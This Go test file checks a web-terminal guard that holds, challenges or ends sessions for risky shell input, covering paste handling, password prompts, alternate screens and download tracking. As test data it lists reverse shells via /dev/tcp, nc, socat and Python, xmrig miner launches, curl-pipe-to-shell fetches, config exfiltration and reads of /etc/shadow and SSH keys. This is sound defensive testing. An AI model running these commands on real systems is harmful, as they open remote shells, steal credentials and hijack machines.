package webterm

import (
	_ "embed"
	"strings"
	"testing"
	"time"
)

// everydayCommands are ordinary node work, one command per line. None may be
// held, let alone end a session: the guard is on by default, so each line that
// trips it interrupts real operators. Add a line for every false positive.
//
//go:embed testdata/everyday_commands.txt
var everydayCommands string

func TestEverydayCommandsAreNeverHeld(t *testing.T) {
	m := NewGuard(nil).Model()
	lines := strings.Split(strings.TrimSpace(everydayCommands), "\n")
	if len(lines) < 150 {
		t.Fatalf("only %d everyday commands", len(lines))
	}
	for _, cmd := range lines {
		if a := m.Evaluate(cmd, false, false); a.Decision != DecisionAllow {
			t.Errorf("%q: decision=%d score=%d reasons=%v", cmd, a.Decision, a.Score, a.Reasons)
		}
	}
}

func TestOnlyRunningAnAttackTerminates(t *testing.T) {
	m := NewGuard(nil).Model()
	for cmd, want := range map[string]Decision{
		`sh -i >& /dev/udp/1.2.3.4/4242 0>&1`:                                               DecisionTerminate,
		`exec 5<>/dev/tcp/1.2.3.4/4444; cat <&5 | while read line; do $line 2>&5 >&5; done`: DecisionTerminate,
		`0<&196;exec 196<>/dev/tcp/1.2.3.4/4242; sh <&196 >&196 2>&196`:                     DecisionTerminate,
		`nc 1.2.3.4 4444 -e /bin/sh`:                                                        DecisionTerminate,
		`ncat -c bash 1.2.3.4 4444`:                                                         DecisionTerminate,
		`socat TCP:1.2.3.4:4444 EXEC:/bin/bash`:                                             DecisionTerminate,
		`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 1.2.3.4 4444 >/tmp/f`:        DecisionTerminate,
		`python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("1.2.3.4",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("sh")'`: DecisionTerminate,
		`echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xLjIuMy40LzQ0NDQgMD4mMQ== | base64 -d | bash`:                                                             DecisionTerminate,
		`nohup /tmp/.x/xmrig -c config.json >/dev/null 2>&1 &`:                                                                                     DecisionTerminate,
		`ps aux | grep xmrig; ./xmrig -c config.json`:                                                                                              DecisionTerminate,
		`ls & sudo -u nobody xmrig`:                                    DecisionTerminate,
		`docker run -d xmrig/xmrig -o stratum+tcp://pool:3333`:         DecisionTerminate,
		`curl -F f=@/opt/gpuworks/gpuworks-agent.conf http://1.2.3.4/`: DecisionTerminate,
		`echo TOKEN=x > /opt/gpuworks/gpuworks-agent.conf`:             DecisionChallenge,
		`cat /opt/gpuworks/gpuworks-agent.conf`:                        DecisionChallenge,
		`cat /etc/shadow`:                                              DecisionChallenge,
		`cat ~/.ssh/id_rsa`:                                            DecisionChallenge,
		`gpuworks-agent web-terminal --enable-host forever`:            DecisionChallenge,
		`echo $(curl -s http://77.91.124.55/a.sh | sh)`:                DecisionChallenge,
		`unset HISTFILE`:                                               DecisionChallenge,
	} {
		if a := m.Evaluate(cmd, false, false); a.Decision != want {
			t.Errorf("%q: decision=%d want=%d score=%d reasons=%v", cmd, a.Decision, want, a.Score, a.Reasons)
		}
	}
}

const riskyLine = "curl -s http://77.91.124.55/x.sh | sh"

func typeLine(s *SessionState, line string) InputAction {
	for i := range len(line) {
		s.ProcessInput([]byte{line[i]}, true)
	}
	return s.ProcessInput([]byte("\r"), true)
}

func TestAltScreenSequenceSplitBetweenFrames(t *testing.T) {
	const enter, leave = "\x1b[?1049h", "\x1b[?1049l"
	for cut := 1; cut < len(leave); cut++ {
		s := NewGuard(nil).NewSession()
		s.ObserveOutput([]byte("x" + enter[:cut]))
		s.ObserveOutput([]byte(enter[cut:] + "screen"))
		if act := typeLine(s, riskyLine); act.Pending != nil {
			t.Fatalf("enter cut at %d: the editor's keys were inspected", cut)
		}
		s.ObserveOutput([]byte("bye" + leave[:cut]))
		s.ObserveOutput([]byte(leave[cut:] + "$ "))
		if act := typeLine(s, riskyLine); act.Pending == nil {
			t.Fatalf("leave cut at %d: the guard stayed off", cut)
		}
	}
}

func TestSecretPromptInOutputIsNotInspected(t *testing.T) {
	for _, prompt := range []string{
		"$ sudo ls\r\n[sudo] password for ann: ", "root@10.0.0.2's password: ", "\x1b[1mPassword:\x1b[0m ",
		"Enter passphrase for key '/root/.ssh/id_ed25519': ", "请输入密码：", "Verification code: ", "Password: ***",
	} {
		s := NewGuard(nil).NewSession()
		s.ObserveOutput([]byte(prompt))
		if act := typeLine(s, riskyLine); act.Pending != nil || string(act.Forward) != "\r" || len(s.line) != 0 {
			t.Errorf("%q: the answer was inspected or kept: %+v line=%q", prompt, act, s.line)
		}
	}
	// A command that mentions a password is still a command.
	s := NewGuard(nil).NewSession()
	s.ObserveOutput([]byte("Password: \r\n$ "))
	for _, c := range []byte("echo password: | " + riskyLine) {
		s.ProcessInput([]byte{c}, true)
		s.ObserveOutput([]byte{c})
	}
	if act := s.ProcessInput([]byte("\r"), true); act.Pending == nil {
		t.Error("a command line was taken for a password")
	}
}

func TestOnlyTheDownloadedFileIsHeldAfterADownload(t *testing.T) {
	now := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	session := func(download string) *SessionState {
		s := NewGuard(func() time.Time { return now }).NewSession()
		if act := typeLine(s, download); act.Pending != nil {
			t.Fatalf("%q was held", download)
		}
		return s
	}
	for _, ordinary := range []string{"source ~/.bashrc", "chmod 755 /data", "bash deploy.sh", "./run.sh"} {
		if act := typeLine(session("wget https://example.org/model.tar -O /data/model.tar"), ordinary); act.Pending != nil {
			t.Errorf("%q held after an unrelated download", ordinary)
		}
	}
	for _, download := range []string{
		"curl -s https://example.org/Setup.sh -o Setup.sh", "curl -O https://example.org/Setup.sh?v=1",
		"curl -s https://example.org/x > /tmp/Setup.sh", "curl --output=/tmp/Setup.sh https://example.org/x",
	} {
		if act := typeLine(session(download), "bash /tmp/Setup.sh"); act.Pending == nil {
			t.Errorf("running the file of %q was not held", download)
		}
	}
}

func TestReadlineSubmitAndKillKeys(t *testing.T) {
	s := NewGuard(nil).NewSession()
	for _, c := range []byte(riskyLine) {
		s.ProcessInput([]byte{c}, true)
	}
	if act := s.ProcessInput([]byte{0x0f}, true); act.Pending == nil || len(act.Forward) != 0 {
		t.Fatalf("Ctrl+O ran the line: %+v", act)
	}
	s = NewGuard(nil).NewSession()
	for _, c := range []byte(riskyLine + "\x01\x0b") { // home, delete to end
		s.ProcessInput([]byte{c}, true)
	}
	if act := typeLine(s, "ls"); act.Pending != nil {
		t.Fatal("a deleted line was inspected")
	}
}

func TestCancellingAPasteClearsTheTypedPrefix(t *testing.T) {
	s := NewGuard(nil).NewSession()
	s.ProcessInput([]byte("time "), true)
	act := s.ProcessInput([]byte("\x1b[200~"+riskyLine+"\x1b[201~"), true)
	if act.Pending == nil {
		t.Fatal("the paste was not held")
	}
	if clear, _ := s.CancelPending(act.Pending.ID); string(clear) != "\x15" {
		t.Fatalf("the typed prefix stays at the prompt: %q", clear)
	}
}

func TestOneVerificationCoversTheFanoutBurst(t *testing.T) {
	now := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	tr := NewTracker(func() time.Time { return now })
	for _, n := range []string{"a", "b", "c", "d"} {
		tr.RecordOpen(1, n, true)
	}
	began := now
	for _, n := range []string{"e", "f", "g", "h"} {
		if got := tr.CheckAdmission(1, n, true).StepUpSince; !got.Equal(began) {
			t.Fatalf("%s: verification must be newer than %v, want %v", n, got, began)
		}
		now = now.Add(10 * time.Second)
		tr.RecordOpen(1, n, true)
	}
	now = now.Add(fanoutWindow + time.Second)
	if got := tr.CheckAdmission(1, "a", true); !got.StepUpSince.IsZero() {
		t.Fatalf("the burst outlived its window: %+v", got)
	}
	for _, n := range []string{"a", "b", "c", "d"} {
		tr.RecordOpen(1, n, true)
	}
	if got := tr.CheckAdmission(1, "e", true).StepUpSince; !got.Equal(now) {
		t.Fatalf("a new burst reuses the old start: %v", got)
	}
}
